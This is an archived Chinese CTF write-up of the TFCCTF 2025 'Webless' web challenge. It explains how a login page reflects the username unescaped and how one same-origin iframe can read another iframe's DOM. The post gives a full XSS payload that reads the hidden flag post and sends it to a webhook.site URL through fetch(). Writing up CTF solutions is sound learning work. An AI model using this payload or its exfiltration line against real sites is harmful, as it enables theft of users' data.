---
title: TFCCTF2025 Webless
author: D05TL3
blog_name: D05TL3's blog
blog_url: https://ml-hacker.github.io/
source_url: https://ml-hacker.github.io/posts/tfcctf2025-webless
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- delete blog
- 安全
- 博客
summary: CTF 比赛题目的解题思路与复现记录。
license: 版权归原作者所有
content_hash: sha256:2669150caed02fa8118f7b1fda374ab3c03441b9a6272791d6a526f3a591b8f7
---

> **原文标题**：TFCCTF2025 Webless
> **作者 / 博客**：D05TL3（[D05TL3's blog](https://ml-hacker.github.io/)）
> **原文链接**：<https://ml-hacker.github.io/posts/tfcctf2025-webless>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

感谢bao师傅给的题目环境，再次为bao师傅感到惋惜，respect

# WEBLESS

进入页面发现有注册和登录的功能

![](./images/01.webp)

主要看到这几个地方

```tag
@app.route("/login", methods=["GET", "POST"])
def login():
    if "username" in session:
        return redirect(url_for("index"))

    username = request.args.get("username") or request.form.get("username")
    password = request.args.get("password") or request.form.get("password")

    if username and password:
        if username in users and users[username] == password:
            session["username"] = username
            return redirect(url_for("index"))
        return render_template("invalid.html", user=username), 401

    return render_template("login.html")
```

这里在用户名错误的时候会重定向到401页面，这个地方可以触发一个xss

![](./images/02.webp)

在report的页面做了CSP限制

```tag
resp.headers["Content-Security-Policy"] = "script-src 'none'; style-src 'self'"
```

最后要拿到post/0

```tag
users = {ADMIN_USERNAME: ADMIN_PASSWORD}
     = [{
    "id": 0,
    "author": ADMIN_USERNAME,
    "title": "FLAG",
    "description": FLAG,
    "hidden": True
}]
```

这里学到的新思路就是

```tag
同域的iframe之间能互相获取DOM树
```

并且iframe是具有独立的dom树的
所以我们的思路就是利用iframe打开post/0然后再开一个iframe跳转到上面能触发xss的401页面，将flag外带出来
脚本：

```tag
<script>
const parent = window.parent;
const iframe = parent.document.getElementById('flag');
const iframe_content = iframe.contentDocument;
const flag = iframe_content.getElementById('description').innerText;
fetch('https://webhook.site/6052234e-4f53-4fad-97c4-0da418a1c062/?flag='+flag);
</script>
```

playload:

```tag
<iframe id="flag" src="/post/0" style="width:0;height:0;border:0;visibility:hidden"></iframe>
<img a="wait" src="x">
<img a="wait" src="x">
<img src="x">
<img src="x">
<img src="x">
<img src="x">
<img src="x">
<iframe credentialless src="/login?username=%3Cscript%3E+const+parent+%3D+window.parent%3B+const+iframe+%3D+parent.document.getElementById%28%27flag%27%29%3B+const+iframe_content+%3D+iframe.contentDocument%3B+const+flag+%3D+iframe_content.getElementById%28%27description%27%29.innerText%3B+fetch%28%27https%3A%2F%2Fwebhook.site%2F6052234e-4f53-4fad-97c4-0da418a1c062%2F%3Fflag%3D%27%2Bflag%29+%3C%2Fscript%3E&password=1" style="width:0;height:0;border:0;visibility:hidden"></iframe>
```

![](./images/03.webp)

这个比赛先复现这一个了，因为其他题目环境有问题来着，弄了两天了，下次遇到相同知识点再学就行了，没必要死磕
